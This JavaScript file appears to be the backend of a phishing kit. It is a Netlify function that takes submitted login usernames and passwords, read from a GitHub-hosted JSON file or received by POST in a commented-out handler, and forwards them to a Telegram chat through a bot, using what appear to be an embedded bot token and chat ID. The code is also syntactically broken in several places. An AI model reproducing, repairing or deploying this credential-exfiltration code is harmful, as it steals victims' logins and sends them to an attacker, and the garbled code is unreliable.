// netlify/functions/send-to-telegram.js
// import express from "express";
//import fetch from "node-fetch";
// import dotenv from "dotenv";
// dotenv.config();

// const app = express();
// app.use(express.json());

// app.post("/send", async(req, res) => {
// const { loginPageUsername, loginPagePassword } = req.body;
// const botToken = process.env . AAG9wsb5v4BTCpOMNbdZU2nlUBmZ0EN6uAM; // set in Netlify dashboard
// const chatId = process.env .7753943585;
const fetch = require("node-fetch");
const TelegramBot = require("node-telegram-bot-api")

const bot = new TelegramBot(process.env .8298412989: AAG9wsb5v4BTCpOMNbdZU2nlUBmZ0EN6uAM);
const chatId = process.env .7753943585;

const gitHubDataUrl = "https://raw.githubusercontent.com/Grodds1/Optimum/git.json";

let lastCount = 0;

async function fetchAndSend() {
    try {
        const response = await fetch(gitHubDataUrl);
        const data = await response.json();

        if (data.length > lastCount) {
            const newEntries = data.slice(lastcount);
            for (const entry of newEntries) {
                await bot.sendMessage(chatId, 'New Submission: ${entry.loginPageUsername}, ${entry.loginPagePassword}');
            }
            lastCount = data.length;
        } else {
            console.log("No Submissions Yet.");
        } catch (err) {
            console.error("Error fetching data:", err);
        }
    }

    fetchAndSend();
    // }

    // export async function handler(event) {
    //     if (event.httpMethod !== "POST") {
    //         return { statusCode: 405, body: "Method Not Allowed" };
    //     }

    //     const { loginPageUsername, loginPagePassword } = JSON.parse(event.body || "{}");
    //     const botToken = process.env .8298412989: AAG9wsb5v4BTCpOMNbdZU2nlUBmZ0EN6uAM; // set in Netlify dashboard
    //     const chatId = process.env .7753943585;

    //     try {
    //         const response = await fetch('https://api.telegram.org/bot$8298412989:AAG9wsb5v4BTCpOMNbdZU2nlUBmZ0EN6uAM/sendMessage', {
    //             method: "POST",
    //             headers: { "Content-Type": "application/json" },
    //             body: JSON.stringify({
    //                 chat_id: chatId,
    //                 text: 'submission:\nUser: ${loginPageUsername}\nPass: ${loginPagePassword}'
    //             })
    //         });

    //         const data = await response.json();
    //         res.json(data);
    //         return { statusCode: 200, body: JSON.stringify(data) };
    //     } catch (err) {
    //         return { statusCode: 500, body: 'Error: ${err.message}' };
    //     }
    //     app.listen(3000, () => console.log("Server running at http://localhost:3000"))
    // };